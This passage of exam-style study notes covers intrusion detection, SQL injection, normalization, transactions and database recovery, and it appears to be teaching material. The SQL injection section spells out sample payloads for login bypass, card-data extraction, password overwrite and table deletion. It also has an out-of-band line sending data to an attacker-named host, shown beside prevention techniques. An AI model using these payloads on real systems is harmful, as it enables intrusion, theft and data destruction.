   - Evidence for audits

4. **Incident Response:**
   - Faster response to threats
   - Alerts security team
   - Provides attack details

5. **Policy Enforcement:**
   - Ensures security policies followed
   - Detects policy violations
   - Monitors user behavior

6. **Forensic Analysis:**
   - Detailed logs for investigation
   - Helps understand attack patterns
   - Legal evidence

7. **Prevents Data Loss:**
   - Stops unauthorized data access
   - Detects data exfiltration
   - Protects sensitive information

8. **Network Visibility:**
   - Comprehensive network view
   - Identifies vulnerabilities
   - Maps network traffic

---

**Detection Methods of IDS:**

**1. Signature-Based Detection (Pattern Matching):**

**How It Works:**
- Compares traffic against database of known attack signatures
- Like antivirus pattern matching
- Database contains attack fingerprints

**Example:**
```
Known SQL Injection Pattern:
' OR '1'='1

IDS sees:
Login attempt: admin' OR '1'='1--
ALERT: SQL Injection detected!
```

**Advantages:**
- High accuracy for known attacks
- Low false positives
- Fast detection
- Easy to understand

**Disadvantages:**
- Cannot detect new/unknown attacks (zero-day)
- Requires constant updates
- Signature database grows large
- Can be evaded by variations

---

**2. Anomaly-Based Detection (Behavior-Based):**

**How It Works:**
- Establishes baseline of normal behavior
- Detects deviations from baseline
- Uses statistical methods, machine learning

**Example:**
```
Normal behavior:
User Alice logs in 9 AM, downloads 10 MB/day

Anomaly detected:
Alice logs in 3 AM, downloads 5 GB
ALERT: Unusual behavior!
```

**Techniques:**
- Statistical analysis
- Machine learning
- Neural networks
- Bayesian networks

**Advantages:**
- Detects unknown attacks
- Adapts to environment
- Catches zero-day exploits
- Detects insider threats

**Disadvantages:**
- High false positive rate
- Difficult to tune
- Baseline setup time
- Legitimate changes trigger alerts

---

**3. Stateful Protocol Analysis:**

**How It Works:**
- Understands protocol specifications
- Tracks protocol state
- Detects violations of protocol standards

**Example:**
```
HTTP Protocol:
Normal: GET request → Server response → Connection close

Anomaly:
GET request → GET request → GET request (no response)
ALERT: Protocol violation - possible DoS attack!
```

**Advantages:**
- Detects protocol-specific attacks
- Less false positives than anomaly detection
- Understands context

**Disadvantages:**
- Resource intensive
- Complex to implement
- May not detect encrypted traffic

---

**4. Hybrid Detection:**

Combines multiple methods for better accuracy.

**Example:**
```
Signature-based: Detects known attacks
Anomaly-based: Catches new threats
Protocol analysis: Validates protocol behavior

Result: Comprehensive protection
```

---

**Comparison:**

| Method | Accuracy | False Positives | Zero-Day | Performance |
|--------|----------|-----------------|----------|-------------|
| Signature-Based | High | Low | No | Fast |
| Anomaly-Based | Moderate | High | Yes | Slow |
| Protocol Analysis | Good | Moderate | Partial | Moderate |
| Hybrid | High | Moderate | Yes | Moderate |

**Real-World Examples:**

**1. Signature Detection:**
```
Snort Rule:
alert tcp any any -> any 80 (content:"admin' OR '1'='1"; msg:"SQL Injection Attempt"; sid:1000001;)
```

**2. Anomaly Detection:**
```
Baseline:
Average login attempts/hour: 50
Current: 5000 login attempts/hour
Deviation: 9900% increase
ALERT: Possible brute force attack
```

**3. Protocol Analysis:**
```
Normal SMTP:
HELO → MAIL FROM → RCPT TO → DATA → QUIT

Detected:
HELO → HELO → HELO (repeating)
ALERT: SMTP protocol abuse
```

---

## Q29. SQL Injection

**Definition:**
Security vulnerability where attacker inserts malicious SQL code into application queries, manipulating database operations.

**How It Works:**

**Vulnerable Code:**
```python
username = input("Enter username: ")
password = input("Enter password: ")

query = "SELECT * FROM users WHERE username='" + username + "' AND password='" + password + "'"
```

**Normal Usage:**
```
Input:
username: john
password: pass123

Query: SELECT * FROM users WHERE username='john' AND password='pass123'
✓ Works as expected
```

**SQL Injection Attack:**
```
Input:
username: admin' OR '1'='1
password: anything

Query: SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'

Result: 
- '1'='1' is always TRUE
- Bypasses authentication
- Attacker logs in as admin!
```

**Types of SQL Injection:**

**1. In-Band SQL Injection:**

**a) Error-Based:**
```
Input: admin' AND 1=CONVERT(int, (SELECT @@version))--

Response shows error message with database version
```

**b) Union-Based:**
```
Input: ' UNION SELECT username, password FROM users--

Returns data from users table
```

**2. Blind SQL Injection:**

**a) Boolean-Based:**
```
Query: SELECT * FROM products WHERE id=1 AND 1=1--
(Page loads normally - TRUE)

Query: SELECT * FROM products WHERE id=1 AND 1=2--
(Page error - FALSE)

Use TRUE/FALSE responses to extract data bit by bit
```

**b) Time-Based:**
```
Query: SELECT * FROM products WHERE id=1; WAITFOR DELAY '00:00:05'--
(Response delayed - vulnerable)
```

**3. Out-of-Band SQL Injection:**
```
Attacker triggers database to send data to external server
Query: '; EXEC master..xp_dnslog 'data.attacker.com'--
```

**Common Attack Examples:**

**1. Authentication Bypass:**
```sql
-- Login form
Username: ' OR '1'='1' --
Password: [anything]

-- Generated query
SELECT * FROM users WHERE username='' OR '1'='1' --' AND password='[anything]'
-- Always returns TRUE, logs in as first user
```

**2. Data Extraction:**
```sql
-- Search field
Input: ' UNION SELECT credit_card, cvv, expiry FROM payments--

-- Gets all credit card data
```

**3. Data Modification:**
```sql
-- Update profile
Input: '; UPDATE users SET password='hacked' WHERE username='admin'--

-- Changes admin password
```

**4. Data Deletion:**
```sql
-- Comment field
Input: '; DROP TABLE users; --

-- Deletes entire users table!
```

**Prevention Techniques:**

**1. Parameterized Queries (Prepared Statements):**
```python
# Safe code
query = "SELECT * FROM users WHERE username=? AND password=?"
cursor.execute(query, (username, password))
```

**2. Stored Procedures:**
```sql
CREATE PROCEDURE login (@username VARCHAR(50), @password VARCHAR(50))
AS
SELECT * FROM users WHERE username=@username AND password=@password
```

**3. Input Validation:**
```python
import re

def validate_username(username):
    if re.match("^[a-zA-Z0-9_]+$", username):
        return True
    return False
```

**4. Escape Special Characters:**
```python
username = mysql.escape_string(username)
```

**5. Least Privilege:**
```sql
-- Application database user should have limited permissions
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app_user'@'localhost';
-- Don't grant DROP, CREATE, etc.
```

**6. Web Application Firewall (WAF):**
```
ModSecurity rules detect and block SQL injection attempts
```

**7. Error Handling:**
```python
try:
    execute_query()
except Exception:
    # Don't show database errors to user
    return "An error occurred"
```

**Detection:**
- Monitor for SQL keywords in input
- Analyze query patterns
- Use IDS/IPS
- Regular security audits
- Penetration testing

---

## Q30. IDS Advantages and Disadvantages

**Advantages:**

**1. Threat Detection:**
- Real-time monitoring
- Identifies malicious activities
- Catches attacks before damage

**2. Network Visibility:**
- Complete traffic analysis
- Identifies network weaknesses
- Maps network topology

**3. Compliance:**
- Meets regulatory requirements
- Audit trail maintenance
- Evidence for investigations

**4. Early Warning:**
- Alerts security team immediately
- Prevents attack progression
- Reduces response time

**5. Forensic Support:**
- Detailed logs
- Attack reconstruction
- Legal evidence

**6. Policy Enforcement:**
- Ensures adherence to security policies
- Monitors user behavior
- Detects policy violations

**7. Multiple Attack Detection:**
- DDoS attacks
- Malware
- Port scans
- Brute force
- SQL injection
- Zero-day exploits

**8. Cost-Effective:**
- Prevents costly breaches
- Reduces incident response costs
- Protects reputation

**9. Insider Threat Detection:**
- Monitors internal activities
- Detects unauthorized access
- Prevents data theft by employees

**10. Integration:**
- Works with other security tools
- SIEM integration
- Automated response systems

---

**Disadvantages:**

**1. False Positives:**
- Legitimate traffic flagged as attack
- Alert fatigue
- Wastes security team time
- Example: System update flagged as suspicious activity

**2. False Negatives:**
- Real attacks not detected
- Zero-day exploits missed
- Encrypted traffic unanalyzed
- Security gap

**3. Performance Impact:**
- Network slowdown
- High resource consumption (CPU, memory)
- May affect production systems

**4. Complexity:**
- Difficult to configure
- Requires expertise
- Steep learning curve
- Ongoing tuning needed

**5. High Cost:**
- Initial investment (hardware/software)
- Maintenance costs
- Skilled personnel required
- Training expenses

**6. Encrypted Traffic:**
- Cannot inspect SSL/TLS traffic
- Attackers use encryption
- Blind spot in monitoring

**7. Passive Nature:**
- Only detects, doesn't prevent
- Requires IPS for active blocking
- Reactive rather than proactive

**8. Signature Updates:**
- Constant updates needed
- Delay between attack emergence and signature
- Database management overhead

**9. Evasion Techniques:**
- Attackers can bypass IDS
- Obfuscation methods
- Fragmentation attacks
- Timing attacks

**10. Alert Overload:**
- Too many alerts
- Difficult to prioritize
- Important alerts missed
- Requires correlation tools

**11. Limited Scope:**
- Only monitors network traffic
- Cannot detect all insider threats
- Application-level attacks may pass through

**12. Placement Challenges:**
- Wrong placement = ineffective
- Multiple sensors needed
- Coverage gaps possible

**Mitigation Strategies:**

**For False Positives:**
- Fine-tune rules
- Whitelist known good traffic
- Machine learning for accuracy

**For Performance:**
- Hardware acceleration
- Distributed deployment
- Optimize rules

**For Encryption:**
- SSL inspection
- Endpoint detection
- Application-level monitoring

**For Complexity:**
- Managed security services
- Automation tools
- Regular training

---

# 2 MARKS QUESTIONS

## Q1. Objectives of Database Design

1. **Data Integrity:** Ensure accuracy and consistency
2. **Eliminate Redundancy:** Minimize data duplication
3. **Efficient Storage:** Optimize disk space usage
4. **Performance:** Fast query execution
5. **Scalability:** Handle growing data
6. **Security:** Protect sensitive information
7. **Maintainability:** Easy updates and modifications
8. **Data Independence:** Logical and physical separation

---

## Q2. BCNF and DKNF

**BCNF (Boyce-Codd Normal Form):**
- Stricter version of 3NF
- Every determinant must be a candidate key
- Eliminates all anomalies based on functional dependencies
- Formula: For every FD X→Y, X must be a superkey

**DKNF (Domain-Key Normal Form):**
- Highest normal form
- Every constraint is logical consequence of domain constraints and key constraints
- No insertion, deletion, or update anomalies
- Difficult to achieve in practice
- Theoretical ideal

---

## Q3. Steps in Database Design

1. **Requirements Analysis:** Gather user needs
2. **Conceptual Design:** Create ER diagram
3. **Logical Design:** Convert to relational schema
4. **Normalization:** Apply normal forms
5. **Schema Refinement:** Optimize structure
6. **Physical Design:** Choose storage structures, indexes
7. **Implementation:** Create database and tables
8. **Testing:** Validate design
9. **Deployment:** Move to production
10. **Maintenance:** Monitor and optimize

---

## Q4. Many-to-Many Relationships

**Definition:** Multiple entities on both sides can be associated with multiple entities on the other side.

**Example:**
Students enroll in multiple Courses
Courses have multiple Students

**Breaking into 1:N and N:1:**

Create junction/bridge table:
```
Student (1) ----< Enrollment >---- (N) Course

Tables:
Student: StudentID, Name
Enrollment: StudentID, CourseID (composite PK)
Course: CourseID, CourseName

Result:
Student (1) ----< Enrollment (N)
Enrollment (N) >---- (1) Course
```

---

## Q5. Importance of Denormalization

1. **Improved Query Performance:** Reduces joins
2. **Faster Reads:** Pre-computed aggregates
3. **Simpler Queries:** Less complex SQL
4. **Reduced CPU:** Fewer calculations at runtime
5. **Better for Reporting:** Data warehousing
6. **When to Use:**
   - Read-heavy applications
   - Reporting databases
   - Data warehouses
   - Performance critical systems

**Trade-off:** Speed vs. redundancy and update complexity

---

## Q6. When to Avoid Indexing

1. **Small Tables:** Overhead not worth it
2. **Frequently Updated Columns:** Slow INS/UPD/DEL
3. **Low Selectivity:** Few distinct values (e.g., gender: M/F)
4. **Large Text Fields:** BLOBs, CLOBs
5. **Temporary Tables:** Short-lived data
6. **High Insert Rate:** Index maintenance costly
7. **Rarely Queried:** Not in WHERE/JOIN clauses

---

## Q7. Domain vs Data Dependency

**Domain:**
- Set of allowable values for an attribute
- Data type constraint
- Example: Age domain = {0-150}, Status domain = {Active, Inactive}

**Data Dependency:**
- Relationship between attributes
- One attribute determines another
- Types: Functional, Multivalued, Join
- Example: StudentID → StudentName (functional dependency)

---

## Q8. Integrity Rules and Business Rule Integrity

**Integrity Rules:**

1. **Entity Integrity:** Primary key not null, unique
2. **Referential Integrity:** Foreign key matches primary key or null
3. **Domain Integrity:** Values within valid domain
4. **Key Integrity:** Unique identification

**Business Rule Integrity:**
- Custom rules specific to business
- Examples:
  - Employee salary > 0
  - Order date ≤ Ship date
  - Discount ≤ 30%
- Enforced via: Triggers, constraints, application logic

---

## Q9. Armstrong's Axioms

Basic rules for functional dependencies:

**1. Reflexivity:**
If Y ⊆ X, then X → Y
Example: {ID, Name} → {ID}

**2. Augmentation:**
If X → Y, then XZ → YZ
Example: If ID → Name, then {ID, Age} → {Name, Age}

**3. Transitivity:**
If X → Y and Y → Z, then X → Z
Example: ID → Dept and Dept → Location, then ID → Location

**Derived Rules:**

**4. Union:**
If X → Y and X → Z, then X → YZ

**5. Decomposition:**
If X → YZ, then X → Y and X → Z

**6. Pseudotransitivity:**
If X → Y and WY → Z, then WX → Z

---

## Q10. Functional Dependency Types & Invalid FD

**Types:**

1. **Trivial FD:** X → Y where Y ⊆ X
   Example: {ID, Name} → {ID}

2. **Non-trivial FD:** X → Y where Y ⊄ X
   Example: ID → Name

3. **Completely Non-trivial:** X → Y where X ∩ Y = ∅
   Example: ID → Name (no overlap)

4. **Partial Dependency:** Non-key attribute depends on part of composite key
   Example: {StudentID, CourseID} → StudentName (2NF violation)

5. **Transitive Dependency:** A → B, B → C (non-key → non-key)
   Example: ID → Dept, Dept → Building (3NF violation)

6. **Multivalued Dependency:** X →→ Y
   Example: Teacher →→ Subject (one teacher, multiple subjects)

**Invalid FD:**
Dependency that doesn't hold for all possible instances
Example: Name → ID (multiple people can have same name)

---

## Q11. Steps in Software Development

1. **Requirements Gathering:** Understand user needs
2. **Analysis:** Define system requirements
3. **Design:** Architecture and database design
4. **Implementation:** Coding
5. **Testing:** Unit, integration, system testing
6. **Deployment:** Release to production
7. **Maintenance:** Bug fixes, updates

---

## Q12. Normalization Steps

1. **1NF:** Atomic values, no repeating groups
2. **2NF:** 1NF + no partial dependencies
3. **3NF:** 2NF + no transitive dependencies
4. **BCNF:** 3NF + every determinant is candidate key
5. **4NF:** BCNF + no multi-valued dependencies
6. **5NF:** 4NF + no join dependencies

---

## Q13. Strong vs Weak Entity

**Strong Entity:**
- Exists independently
- Has own primary key
- Example: Student (StudentID)

**Weak Entity:**
- Depends on strong entity
- No primary key of its own
- Uses discriminator + owner's key
- Example: Dependent (EmployeeID + DependentName)
- Represented by double rectangle in ER diagram

---

## Q14. Physical vs Logical Data Independence

**Logical Data Independence:**
- Change logical schema without affecting external schema
- Modify table structures without changing applications
- Example: Add new column, applications unaffected

**Physical Data Independence:**
- Change physical storage without affecting logical schema
- Modify indexes, file organization
- Example: Change from HDD to SSD, queries unchanged

---

## Q15. Non-Relational Data Models

1. **Document Store:** MongoDB, CouchDB (JSON documents)
2. **Key-Value:** Redis, DynamoDB (simple key-value pairs)
3. **Column-Family:** Cassandra, HBase (wide columns)
4. **Graph:** Neo4j, Amazon Neptune (nodes and edges)
5. **Object-Oriented:** db4o, ObjectDB
6. **Time-Series:** InfluxDB, TimescaleDB
7. **Search Engine:** Elasticsearch, Solr

---

## Q16. Degree vs Cardinality

**Degree of Relationship:**
- Number of entities participating
- Unary (1): Self-relationship
- Binary (2): Two entities
- Ternary (3): Three entities
- Example: Student-Course is binary

**Cardinality of Relationship:**
- Number of instances that can be associated
- 1:1 (One-to-One)
- 1:N (One-to-Many)
- M:N (Many-to-Many)
- Example: Student-Course is M:N

---

## Q17. Total vs Partial Participation

**Total Participation (Mandatory):**
- Every entity must participate
- Double line in ER diagram
- Example: Every Employee must work in a Department

**Partial Participation (Optional):**
- Entity may or may not participate
- Single line in ER diagram
- Example: Not every Employee manages a Project

---

## Q18. Primary Key vs Foreign Key Constraints

**Primary Key:**
- Unique identifier
- Not null
- One per table
- Example: StudentID in Student table

**Foreign Key:**
- References primary key in another table
- Can be null (unless specified)
- Multiple per table
- Enforces referential integrity
- Example: DeptID in Employee references Department(DeptID)

---

## Q19. Similarities: Open-Source vs Commercial Databases

1. Both store and manage data
2. Support SQL (mostly)
3. ACID compliance
4. Support transactions
5. Have backup/recovery features
6. Offer security features
7. Support concurrent users
8. Provide query optimization
9. Have administration tools
10. Support replication

---

## Q20. Database Index with Example

**Definition:** Data structure that improves query performance by providing fast data retrieval.

**Example:**
```
Table: Employee (100,000 records)
Without Index:
SELECT * FROM Employee WHERE EmployeeID = 5000
→ Scans all 100,000 records (slow)

With Index on EmployeeID:
SELECT * FROM Employee WHERE EmployeeID = 5000
→ Direct lookup (fast)
→ Like book index: jump to page directly
```

---

## Q21. Database Index Lookup

Process of using index to find data:

1. **Query Parser** identifies indexed column
2. **Index Search:** Navigate B-tree structure
3. **Locate Pointer:** Find data location
4. **Retrieve Data:** Fetch from disk
5. **Return Result**

**Time Complexity:** O(log n) vs O(n) without index

---

## Q22. Index Structure

**Components:**

1. **Search Key:** Indexed attribute value
2. **Data Pointer:** Location of actual record
3. **Index File:** Separate from data file

**Common Structures:**
- **B-Tree:** Balanced tree, sorted keys
- **B+ Tree:** All data at leaf level
- **Hash:** Hash function for direct access
- **Bitmap:** Bit array for low-cardinality fields

---

## Q23. Exclusion Constraint

**Definition:** Ensures that if two rows are compared on specified columns using specified operators, not all comparisons return true.

**Example:**
```sql
-- Room booking: No overlapping reservations
CREATE TABLE bookings (
    room_id INT,
    during DATERANGE,
    EXCLUDE USING GIST (room_id WITH =, during WITH &&)
);

-- Prevents: Room 101 booked 1-5 Jan AND 3-7 Jan (overlap!)
```

**Use Cases:**
- Prevent scheduling conflicts
- Ensure no overlapping time periods
- Spatial data (no overlapping regions)

---

## Q24. B-Tree Time Complexity

| Operation | Time Complexity |
|-----------|----------------|
| **Select** | O(log n) |
| **Insert** | O(log n) |
| **Update** | O(log n) |
| **Delete** | O(log n) |

**Where n** = number of keys
**Why:** Tree height = O(log n), traverse from root to leaf

---

## Q25. Hashing

**Definition:** Technique that maps search key to bucket/location using hash function.

**Formula:** h(K) = K mod M
- K = key value
- M = number of buckets

**Example:**
```
Keys: 15, 23, 45, 67
Hash function: h(K) = K mod 10

h(15) = 5 → Bucket 5
h(23) = 3 → Bucket 3
h(45) = 5 → Bucket 5 (collision!)
h(67) = 7 → Bucket 7
```

**Collision Resolution:**
- Chaining
- Open addressing
- Linear probing

---

## Q26. Transaction and Properties

**Transaction:** Logical unit of work containing one or more database operations.

**Main Properties (ACID):**

1. **Atomicity:** All or nothing
2. **Consistency:** Valid state to valid state
3. **Isolation:** Concurrent transactions don't interfere
4. **Durability:** Permanent once committed

**Example:**
```sql
BEGIN TRANSACTION;
UPDATE Account SET balance = balance - 100 WHERE id = 1;
UPDATE Account SET balance = balance + 100 WHERE id = 2;
COMMIT;
```

---

## Q27. Strict Schedule

**Definition:** Schedule where transaction neither reads nor writes data written by uncommitted transaction.

**Rules:**
- T1 writes X → T2 cannot read/write X until T1 commits/aborts
- Strongest restriction
- Easiest recovery

**Example:**
```
Strict Schedule:
T1: Write(A)
T1: Commit
T2: Read(A)  ✓ Only after T1 commits

Not Strict:
T1: Write(A)
T2: Read(A)  ✗ Before T1 commits
```

---

## Q28. Two Phases of Two-Phase Locking

**Phase 1: Growing Phase**
- Transaction acquires locks
- Cannot release any lock
- Can only obtain new locks
- Ends when first lock released

**Phase 2: Shrinking Phase**
- Transaction releases locks
- Cannot acquire new locks
- Can only release locks
- Ends when all locks released

**Example:**
```
T1: Lock(A)     ← Growing
T1: Lock(B)     ← Growing
T1: Read(A)
T1: Write(B)
T1: Unlock(A)   ← Shrinking begins
T1: Unlock(B)   ← Shrinking
```

---

## Q29. Three Activities in Update Algorithm (2PL)

1. **Lock Acquisition:**
   - Acquire exclusive lock on data item
   - Wait if lock unavailable
   - Add to lock table

2. **Perform Update:**
   - Read current value
   - Modify data
   - Write new value
   - Log operation

3. **Lock Release:**
   - After commit/abort
   - Release all locks
   - Remove from lock table
   - Notify waiting transactions

---

## Q30. Lock Granularity

**Definition:** Size of data item locked.

**Levels:**

1. **Database Level:** Entire database (coarse)
2. **Table Level:** Whole table
3. **Page/Block Level:** Data page
4. **Row/Tuple Level:** Single record
5. **Field/Column Level:** Specific column (fine)

**Trade-offs:**

| Granularity | Concurrency | Overhead |
|-------------|-------------|----------|
| Coarse (Database) | Low | Low |
| Medium (Table) | Moderate | Moderate |
| Fine (Row) | High | High |

**Example:**
- Row-level: Multiple users update different rows (high concurrency)
- Table-level: Only one user updates at a time (low concurrency)

---

## Q31. Primary Purpose of Recovery Techniques

**Purpose:** Restore database to consistent state after failure while preserving ACID properties.

**Goals:**
1. **Atomicity:** Ensure all-or-nothing transactions
2. **Durability:** Committed changes survive failures
3. **Consistency:** Valid state maintained
4. **Minimize Data Loss:** Restore maximum committed data
5. **Quick Recovery:** Reduce downtime

---

## Q32. Checkpoint Recovery Technique

**How It Works:**

1. **Checkpoint Creation:**
   - Periodically write all modified buffers to disk
   - Write checkpoint record to log
   - Record active transactions

2. **During Failure:**
   - System crashes

3. **Recovery Process:**
   - Start from last checkpoint
   - Redo committed transactions after checkpoint
   - Undo uncommitted transactions after checkpoint

**Advantages:**
- Reduces recovery time
- Don't need to scan entire log
- Start from checkpoint, not beginning

**Example:**
```
Log:
T1: Begin
T1: Write(A)
T2: Begin
T2: Write(B)
<CHECKPOINT (T1, T2)>  ← Checkpoint
T1: Commit
T3: Begin
T3: Write(C)
T2: Commit
→ CRASH

Recovery:
- Start from checkpoint
- Redo: T1, T2 (committed)
- Undo: T3 (uncommitted)
```

---

## Q33. Deferred vs Immediate Updates

**Deferred Updates:**
- Changes NOT written to database until commit
- Modifications kept in buffers/logs
- On commit: Write all changes
- Recovery: Only REDO needed (no UNDO)
- Safer but slower

**Immediate Updates:**
- Changes written to database immediately
- Before commit
- Recovery: Both REDO and UNDO needed
- Faster but more complex recovery

**Example:**

```
Deferred:
T1: Begin
T1: Update A=100 (in buffer only)
T1: Update B=200 (in buffer only)
T1: Commit → Now write to disk

Immediate:
T1: Begin
T1: Update A=100 → Write to disk immediately
T1: Update B=200 → Write to disk immediately
T1: Commit
```

---

## Q34. Role of Transaction Log

**Purpose:** Record all database modifications for recovery and auditing.

**Contains:**
1. Transaction ID
2. Operation type (INSERT/UPDATE/DELETE)
3. Before image (old value)
4. After image (new value)
5. Timestamp
6. Commit/Abort records

**Uses:**

1. **Recovery:** Redo/undo operations
2. **Audit Trail:** Track changes
3. **Replication:** Sync databases
4. **Point-in-Time Recovery:** Restore to specific moment

**Write-Ahead Logging (WAL):**
- Log written before data
- Ensures recovery possible

---

## Q35. Shadow Paging for Atomicity & Durability

**How It Works:**

1. **Two Page Tables:**
   - Current Page Table: Being modified
   - Shadow Page Table: Last committed state

2. **During Transaction:**
   - Modifications use current table
   - Shadow table unchanged

3. **On Commit:**
   - Switch pointer to current table
   - Atomic operation
   - Old shadow becomes current

4. **On Abort:**
   - Discard current table
   - Keep shadow table

**Atomicity:** Single pointer switch (atomic operation)

**Durability:** Committed page table persistent on disk

**Advantages:**
- No log needed
- Simple recovery
- Atomic commits

**Disadvantages:**
- Fragmentation
- Garbage collection needed
- Expensive for large databases

---

## Q36. Purpose of Differential Backup

**Definition:** Backs up all changes since last FULL backup.

**Purpose:**

1. **Faster than Full:** Only changed data
2. **Easier Recovery than Incremental:** Need only full + last differential
3. **Balance:** Speed vs storage
4. **Regular Intervals:** Daily/weekly

**Example:**
```
Sunday: Full Backup (100 GB)
Monday: Differential (5 GB) - Changes since Sunday
Tuesday: Differential (12 GB) - Changes since Sunday
Wednesday: Differential (20 GB) - Changes since Sunday

Recovery on Wednesday:
Restore: Sunday Full + Wednesday Differential
```

---

## Q37. Authentication vs Access Control

**Authentication:**
- **What:** Verifying identity
- **Question:** "Who are you?"
- **Methods:** Password, biometric, token
- **Result:** Identity confirmed

**Access Control:**
- **What:** Determining permissions
- **Question:** "What can you do?"
- **Methods:** ACLs, RBAC, MAC
- **Result:** Access granted/denied

**Example:**
```
Authentication: User logs in with password → Identity verified as "John"
Access Control: System checks if John can access "Financial_Reports" → Access granted (John is Manager)
```

---

## Q38. Access Control vs Access Management

**Access Control:**
- **Technical mechanism**
- Enforces who can access what
- Rules and policies
- Examples: ACLs, permissions, locks

**Access Management:**
- **Administrative process**
- Broader lifecycle management
- Includes provisioning, deprovisioning
- User account creation, role assignment
- Policy definition
- Audit and compliance

**Example:**
- Access Control: Rule "Managers can read financial reports"
- Access Management: Process of making John a Manager, assigning permissions, reviewing quarterly, removing when John leaves

---

## Q39. Zero Trust Security

**Definition:** Security model that assumes no trust by default, even inside network perimeter.

**Principles:**

1. **Never Trust, Always Verify:** Verify every request
2. **Least Privilege:** Minimum necessary access
3. **Assume Breach:** Act as if already compromised
4. **Verify Explicitly:** Use all data points

**Components:**
- Continuous authentication
- Micro-segmentation
- Least privilege access
- Multi-factor authentication
- Encryption everywhere

**Example:** Employee accessing file → Verify identity + device + location + context, every time

---

## Q40. Intrusion in Cybersecurity

**Definition:** Unauthorized attempt to access, manipulate, or damage information system.

**Types:**

1. **Network Intrusion:** Unauthorized network access
2. **Host Intrusion:** Compromise of specific machine
3. **Application Intrusion:** Attack on application vulnerabilities

**Examples:**
- Unauthorized login attempts
- Malware installation
- Data exfiltration
- DDoS attacks
- SQL injection
- Privilege escalation

---

## Q41. IDS vs Firewalls

| Feature | IDS | Firewall |
|---------|-----|----------|
| **Function** | Detects threats | Blocks threats |
| **Action** | Passive (alerts) | Active (prevents) |
| **Layer** | Application layer | Network layer |
| **Analysis** | Deep packet inspection | Header analysis |
| **Position** | Inside network | Perimeter |
| **Response** | Alert admin | Block traffic |
| **False Positives** | Common | Rare |

**Complementary:** Use both for defense-in-depth

---

## Q42. Why IDS Important?

1. **Threat Detection:** Identifies attacks in real-time
2. **Compliance:** Required by regulations (PCI-DSS)
3. **Forensics:** Provides evidence
4. **Early Warning:** Alerts before damage
5. **Policy Enforcement:** Monitors violations
6. **Insider Threats:** Detects internal attacks
7. **Unknown Threats:** Anomaly detection catches zero-days

---

## Q43. IDS vs IPS

| Feature | IDS | IPS |
|---------|-----|-----|
| **Full Name** | Intrusion Detection System | Intrusion Prevention System |
| **Action** | Detects, alerts | Detects, prevents, blocks |
| **Placement** | Out-of-band | In-line |
| **Performance** | No impact | Potential latency |
| **Risk** | False positives annoying | False positives block legitimate traffic |
| **Response** | Passive | Active |

---

## Q44. Key Challenges of IDS Implementation

1. **False Positives:** Too many false alarms
2. **False Negatives:** Missing real attacks
3. **Performance Impact:** Network slowdown
4. **Complexity:** Difficult configuration
5. **Cost:** Expensive (hardware, personnel)
6. **Encrypted Traffic:** Cannot inspect
7. **Alert Overload:** Too many alerts
8. **Skilled Personnel:** Requires expertise
9. **Evasion Techniques:** Attackers bypass
10. **Maintenance:** Constant updates needed

---

## Q45. IDS Insider Threats & Machine Learning

**Can IDS Detect Insider Threats?**

**Yes, using:**
1. **Anomaly Detection:** Unusual behavior patterns
2. **Data Exfiltration Monitoring:** Large downloads
3. **Access Pattern Analysis:** Abnormal access times
4. **Privilege Misuse Detection:** Unauthorized elevation

**Example:** Employee accessing 1000 customer records at 3 AM (anomaly)

---

**Role of Machine Learning in IDS:**

1. **Anomaly Detection:**
   - Learn normal behavior
   - Detect deviations
   - Self-adapting baselines

2. **Pattern Recognition:**
   - Identify attack signatures
   - Classify threats
   - Reduce false positives

3. **Predictive Analysis:**
   - Forecast potential attacks
   - Risk scoring

4. **Automation:**
   - Reduce manual analysis
   - Faster response

**Algorithms Used:**
- Neural networks
- Decision trees
- Support Vector Machines
- Random forests
- Deep learning

**Advantages:**
- Better accuracy
- Adapts to new threats
- Reduces false positives

---

## Q46. Minimum Tables for ER Diagram

**Cannot answer without specific ER diagram.** 

**General Rules:**
- Each strong entity → 1 table
- Each weak entity → 1 table (includes owner's key)
- Many-to-many relationship → 1 junction table
- One-to-many relationship → No extra table (foreign key in "many" side)
- Multi-valued attribute → 1 separate table

---

## Q47. Min/Max Tables for ER Diagram

**Cannot answer without specific ER diagram.**

**General Formula:**

**Minimum Tables:**
Strong entities + Weak entities + M:N relationships

**Maximum Tables:**
All entities + All relationships + All multi-valued attributes

---

## Q48. Derived Attribute

**Definition:** Attribute whose value can be calculated from other attributes. Not stored in database.

**Representation in Data Model:**
- Shown in parentheses or dashed ellipse in ER diagram
- Example: (age) derived from birth_date

**Examples:**
```
age = current_date - birth_date
total_price = quantity × unit_price
full_name = first_name + last_name
years_of_service = current_date - hire_date
```

**Why Not Store:**
- Avoid redundancy
- Automatic updates
- Save storage space

---

## Q49. Multivalued Attribute in E/R Diagram

**Representation:** Double ellipse

**Example:**
```
Employee entity
Attribute: phone_numbers (multivalued)

Drawn as: ((phone_numbers))
```

**In Relational Model:**
Create separate table:
```
Employee: EmployeeID, Name
Phone: EmployeeID, PhoneNumber
```

---

## Q50. Entity vs Attribute

**Entity:**
- **What:** Object/thing with independent existence
- **Example:** Student, Course, Employee
- **Representation:** Rectangle in ER diagram
- **Has:** Multiple attributes

**Attribute:**
- **What:** Property/characteristic of entity
- **Example:** StudentName, Age, Salary
- **Representation:** Ellipse in ER diagram
- **Belongs to:** Entity

**Difference:**
- Entity can exist alone
- Attribute cannot exist without entity

**Example:**
- Entity: CAR
- Attributes: Color, Model, Year, VIN

---

## Q51-57. Recovery Questions (Repeated)

**Q51:** Same as Q31 (Primary purpose of recovery techniques)
**Q52:** Same as Q32 (Checkpoint recovery)
**Q53:** Same as Q34 (Transaction log role)
**Q54:** Same as Q35 (Shadow paging)
**Q55:** Same as Q36 (Differential backup)

**Q56. Types of Recovery Techniques:**

1. **Log-Based Recovery:** REDO/UNDO using logs
2. **Shadow Paging:** Dual page tables
3. **Checkpoint Recovery:** Periodic checkpoints
4. **Media Recovery:** Restore from backup

**Q57. Backup Techniques:**

1. **Full Backup:** Complete database
2. **Incremental Backup:** Changes since last backup (any type)
3. **Differential Backup:** Changes since last full
4. **Mirror Backup:** Real-time replica

---

## Q58. SQL Injection

Same as Q29 detailed answer.

**Brief:** Security vulnerability where attacker inserts malicious SQL code, manipulating database operations.

---

## Q59. Zero Trust Security

Same as Q39.

**Brief:** Security model assuming no trust by default; verify every request regardless of source.

---

## Q60. Authentication vs Authorization

**Authentication:**
- Verifying identity
- "Who are you?"
- Example: Login with password

**Authorization:**
- Determining permissions
- "What can you do?"
- Example: Access to admin panel

---

## Q61. Deferred vs Immediate Updates

Same as Q33.

